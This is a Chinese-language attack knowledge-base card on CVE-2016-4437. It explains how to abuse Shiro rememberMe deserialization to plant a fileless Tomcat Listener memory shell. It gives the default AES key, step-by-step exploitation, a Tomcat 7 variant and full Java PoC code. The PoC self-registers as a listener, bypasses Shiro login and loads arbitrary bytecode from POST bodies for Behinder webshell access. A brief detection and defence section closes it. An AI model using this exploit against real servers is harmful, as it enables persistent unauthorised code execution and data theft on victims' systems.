---
id: web-java-framework-shiro-rememberme-listener-memshell-self-register
title: Shiro rememberMe 单请求注入 Tomcat Listener 内存马：AbstractTranslet+ServletRequestListener 双继承构造器自注册，POST body 分段加载大代码
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-rememberme-listener-memshell-self-register
tags:
- java
- shiro
- rememberme
- deserialization
- memshell
- listener
- tomcat
- standardcontext
- templatesimpl
- persistence
- cve-2016-4437
cve:
- CVE-2016-4437
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:20:05+08:00'
  notes: 已对照原文+4图核对：AbstractTranslet+ServletRequestListener 双继承构造器自注册（图02 defineTransletClasses 的 ABSTRACT_TRANSLET 校验）、WebappClassLoaderBase.getResources.getContext 取 StandardContext、requestInitialized 读 stage=init 的 POST body Base64 后反射 ClassLoader.defineClass+newInstance、TemplatesImpl 每次新建 TransletClassLoader 无法两类接力（图04）、冰蝎 fillContext 以类名 indexOf(PageContext) 匹配（图03，Dr4gonContext→Dr4gonPageContext）、环境冰蝎3连接成功（图01）均与原文一致；Tomcat 7 的 Backg 线程->target->this/usr/bin/bash->ContainerBase.children 变体与原文 T7 类一致，8KB/约7900字节的说法一致。dedup_review 复核成立：dedup top1 为既有 Shiro Filter 马卡（likely_duplicate，simhash2），但本卡注册原语（addApplicationEventListener/applicationEventListenersList vs ApplicationFilterConfig/filterConfigs/addFilterMap）、触发时机（Listener 先于 Shiro Filter，未认证请求也执行）、POST body 加载器与 Tomcat7 Backg 链均实质不同，与 generic Tomcat Listener 卡（要求已有代码执行、无 Shiro 投递）也不同，非同一条链，force/append 合理。8.5.78+ getter 失效为库内既有背景知识非原文；affected_versions 原文未标（Tomcat 8/9、7 为测试环境），不设。PoC 未在本机复跑。
url: /docs/web/java/framework/shiro/web-java-framework-shiro-rememberme-listener-memshell-self-register/
draft: false
kb_aliases:
- Shiro Listener 内存马
- AbstractTranslet ServletRequestListener 双继承
- addApplicationEventListener 自注册
- Shiro 无文件落地 Listener 马
- POST body 加载内存马字节码
- Tomcat Listener 型内存马
---

## 一句话结论

Shiro-550 rememberMe 反序列化可用的前提下，把恶意类写成同时 `extends AbstractTranslet implements ServletRequestListener`：TemplatesImpl 加载并实例化它时（满足 AbstractTranslet 前置检查），构造器经 `WebappClassLoaderBase#getResources().getContext()` 取到 `StandardContext` 并 `addApplicationEventListener(this)` 自注册；此后每个请求的 `requestInitialized` 都会执行恶意逻辑，且因 Listener 先于 Shiro Filter 触发而不受登录拦截。完整类超过 8KB 请求头上限时，首段只投「读 POST body → `defineClass` → `newInstance`」的小加载器，大代码放 body 中按需加载。

## 原理

- **TemplatesImpl 的前置检查**：`defineTransletClasses()` 会校验加载出的类 `superClass.getName().equals(ABSTRACT_TRANSLET)` 才把它作为主 translet（图 02 的 `_transletIndex = i`），随后 `getTransletInstance()` 调用其无参构造器。因此任何经 Shiro rememberMe（或其它 TemplatesImpl 链）加载的恶意类都必须继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet`。
- **Listener 的容器要求**：Tomcat 在 `StandardHostValve.invoke` 中先 `StandardContext.fireRequestInitEvent`，遍历 `getApplicationEventListeners()` 里 `instanceof ServletRequestListener` 的对象调用 `requestInitialized`。要让 `addApplicationEventListener(this)` 注册的实例被回调，恶意类必须再实现 `ServletRequestListener` 接口——于是形成 `AbstractTranslet` + `ServletRequestListener` 双继承。
- **构造器自注册**：反序列化触发 TemplatesImpl 实例化恶意类时，构造器即执行；此时 `Thread.currentThread().getContextClassLoader()` 是 `WebappClassLoaderBase`，`getResources().getContext()` 返回 `StandardContext`（Tomcat 8/9 可用；8.5.78+ 该 getter 废弃恒返回 null，见关联卡）。调用公开方法 `addApplicationEventListener(this)` 把自己加入 `applicationEventListenersList`，无文件落地完成注入。
- **绕过 Shiro 拦截的原理**：Tomcat 组件加载顺序为 Listener → Filter → Servlet，Shiro 的实现是 Filter；`requestInitialized` 在进入 Filter 链之前触发，所以即使请求未登录、会被 Shiro 重定向到登录页，Listener 恶意代码也已执行。原文在 phithon 的 shirodemo 与 hard pentest 环境验证可正常执行命令/连接冰蝎（图 01 为冰蝎 3 连接成功）。
- **8KB 请求头限制**：rememberMe 在 Cookie/请求头中，Tomcat 默认 `maxHttpHeaderSize` 约 8KB；完整内存马类字节码 Base64 后放不进。解法是首段只投极小的 `Init` 类：构造器完成 Listener 自注册；`requestInitialized` 中按 `stage=init` 参数读取 POST body 的 Base64 字节码，反射 `ClassLoader.defineClass(byte[],int,int)` 定义类并 `newInstance()`。于是头里只有小加载器，大代码长度只受 body 限制，缺依赖时也可把相关类全部随 body 载入。
- **为何不能两个类接力**：TemplatesImpl 每次 `defineTransletClasses()` 都通过 `AccessController.doPrivileged` **新建**一个 `TransletClassLoader`（父加载器为 `ObjectFactory.findClassLoader()`，图 04），前后两次 defineClass 的类由不同 ClassLoader 定义、彼此不可见，`Init2` 无法调用 `Init1` 的方法。所以无法用「两个小类接力」绕过 8KB，只能把单个类优化压缩（Tomcat 7 场景原文压到约 7900 字节）。
- **冰蝎 3 兼容**：新版本冰蝎的 `fillContext` 以 `obj.getClass().getName().indexOf("PageContext") >= 0` 判断传入对象（图 03）：类名含 `PageContext` 时反射调用其 `getRequest/getResponse/getSession`，否则按 `Map` 取 `session/response/request`。自定义 PageContext 实现类必须让类名包含 `PageContext`（原文把 `Dr4gonContext` 改名 `Dr4gonPageContext` 后才连上）；旧版冰蝎 beta6 需要真正实现 `getRequest/getResponse/getSession` 的 `PageContext` 子类。
- **回显**：Listener 的 `requestInitialized` 直接持有 `ServletRequestEvent`，可反射 `RequestFacade.request` 拿到 Tomcat `Request`/`Response` 写回显，既可验证注入成功也可做命令回显。

## 触发条件

- 目标使用 Shiro，rememberMe 反序列化可用：默认/已知 AES 密钥（如 `kPH+bIxk5D2deZiIxcaaaA==`），classpath 存在 TemplatesImpl 链（CCK1/CC3/CB 等）。
- 容器为 Tomcat 8/9（`getResources().getContext()` 可用；8.5.78+ 失效）或 Tomcat 7（需另走 ThreadGroup 反射链取 StandardContext，见关联卡）。
- 单条 rememberMe 载荷（含小加载器类字节码）不超过 8KB 请求头上限；大代码经 POST body 投递且 body 未被 WAF 按大小/内容阻断。
- 恶意类字节码与目标 JDK/Tomcat 版本依赖兼容，且未被 RASP/反序列化过滤器拦截 `TemplatesImpl`、`defineClass`、`addApplicationEventListener`。

## 利用步骤

1. 编写 `Init extends AbstractTranslet implements ServletRequestListener`：
   - 构造器：`WebappClassLoaderBase cl = (WebappClassLoaderBase) Thread.currentThread().getContextClassLoader();` `StandardContext ctx = (StandardContext) cl.getResources().getContext();` `ctx.addApplicationEventListener(this);`
   - `transform` 两个重载留空；`requestDestroyed` 留空；`requestInitialized` 中当参数 `stage=init` 时读 body → Base64 解码 → 反射 `ClassLoader.defineClass(byte[],int,int)` → `newInstance()`。
2. 编译 `Init`，用 javassist 等取其字节码，作为 `TemplatesImpl._bytecodes`（`_name` 非空、`_tfactory` 为 `TransformerFactoryImpl`）交给 CCK1/CC3/CB 链生成序列化数据，AES 加密后 Base64 放入 `Cookie: rememberMe=...`。
3. 发送请求触发反序列化：`Init` 构造器执行，Listener 已注册（此时任意请求都会触发 `requestInitialized`）。
4. 发送 `POST ...?stage=init`，body 为真正功能类（回显/命令执行/冰蝎服务端逻辑）字节码的 Base64；Listener 加载并实例化该类。
5. 之后任意请求（含未认证请求）都经 `requestInitialized` 执行；用 `cmd` 参数回显或冰蝎客户端（Behinder 3）连接验证。
6. Tomcat 7 变体：`getResources().getContext()` 取不到时，遍历 `Thread.currentThread().getThreadGroup().threads`，取名字含 `Backg` 的后台线程 → 反射 `target` → `this$0`（ContainerBase/Engine）→ `ContainerBase.children` 取各 Host → 再取 Host 的 `children` 对每个 `StandardContext` 调用 `addApplicationEventListener(this)`；因无法两段接力，需把类压缩到 8KB 以内（原文约 7900 字节）。

## PoC

```java
public class Init extends AbstractTranslet implements ServletRequestListener {
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException { }
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException { }
    public Init() throws Exception {
        super();
        super.namesArray = new String[]{"ccdr4gon"};
        WebappClassLoaderBase cl = (WebappClassLoaderBase) Thread.currentThread().getContextClassLoader();
        StandardContext ctx = (StandardContext) cl.getResources().getContext();
        ctx.addApplicationEventListener(this);          // 反序列化时自注册
    }
    public void requestDestroyed(ServletRequestEvent sre) { }
    public void requestInitialized(ServletRequestEvent sre) {
        try {
            RequestFacade rf = (RequestFacade) sre.getServletRequest();
            Field f = rf.getClass().getDeclaredField("request");
            f.setAccessible(true);
            Request request = (Request) f.get(rf);
            if (request.getParameter("stage").equals("init")) {
                StringBuilder sb = new StringBuilder();
                BufferedReader br = request.getReader();
                String line;
                while ((line = br.readLine()) != null) sb.append(line);
                byte[] payload = Base64.getDecoder().decode(sb.toString());
                Method m = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
                m.setAccessible(true);
                Class clazz = (Class) m.invoke(Thread.currentThread().getContextClassLoader(), payload, 0, payload.length);
                clazz.newInstance();                     // 执行 body 中功能类
            }
        } catch (Exception ignored) { }
    }
}
```

原文在 Tomcat 8/9 环境注入后可用冰蝎 3 连接并通过 `stage=init` 加载后续 payload；PoC 未在本机执行。

## 变体与关联

- **同类内存马对照**：Shiro rememberMe 注入 Filter 内存马（静态块 + `ApplicationFilterConfig`/`filterConfigs` 注册）见 [[web-java-framework-shiro-rememberme-filter-memshell-static-block]]；本卡是 Listener 型（`addApplicationEventListener` + `requestInitialized`），注册原语与触发点不同。通用 Listener 注入（JSP 场景）见 [[web-java-component-tomcat-listener-memshell]]。
- **8KB 的其它解法**：两段式 ShellLoader 经 TomcatEcho 链从 body 取类见 [[web-java-framework-shiro-rememberme-two-stage-memshell-loader]]；反射修改 `headerBufferSize`/`setMaxHttpHeaderSize` 抬高头上限见 [[web-java-framework-shiro-rememberme-header-size-reflect-raise-limit-memshell]]。本卡利用 Listener 天然持有 request，无需 TomcatEcho 链。
- **Tomcat 7 取 StandardContext**：通用的 ThreadGroup→Acceptor/StandardEngine→Engine→Host→Context 全版本链路见 [[web-java-component-tomcat-standardcontext-threadgroup-acceptor-all-version]]；本卡的 `Backg` 后台线程链是其更短的 Tomcat 7 实用变体，最终都落在 `ContainerBase.children`。
- **冰蝎兼容**：把冰蝎 3 服务端协议搬进内存马的细节（AES、`defineClass`、HashMap 伪造 pageContext、SpringBoot filterConfigs 父类差异）见 [[web-java-framework-shiro-behinder-filter-memshell-protocol-bridge]]；本卡补充「自定义 PageContext 子类类名必须含 `PageContext`」的匹配细节。
- **gadget 链**：原文入口链为 CommonsCollectionsK1_1（`TiedMapEntry`→`LazyMap`→`InstantiateTransformer`→`TrAXFilter`→`TemplatesImpl`），与库内 CC3/TrAXFilter、CC11/TiedMapEntry 系列同 sink，按需选用。
- 边界：Tomcat 8.5.78+ `getResources()` 返回 null；JDK 17+ 强封装增加反射难度；重启清除 Listener；RASP 拦截时失败。

## 检测与防御

- 检测：运行期 `StandardContext.applicationEventListenersList` 出现非部署包内、类名异常的 `ServletRequestListener`；`addApplicationEventListener`、`ClassLoader#defineClass`、`TemplatesImpl.newTransformer` 调用；rememberMe Cookie 为加密序列化载荷且伴随 `stage=init` 的 POST body 大 Base64。
- 处置：重启应用清除内存马；Arthas/heap dump 枚举 Listener 列表与 ClassLoader 中异常类。
- 防御：升级 Shiro、轮换并随机化 rememberMe 密钥、禁用 rememberMe；对反序列化启用 ObjectInputFilter/JEP 290 白名单与 RASP；封堵任意代码执行入口；限制超长 Cookie/异常 body。
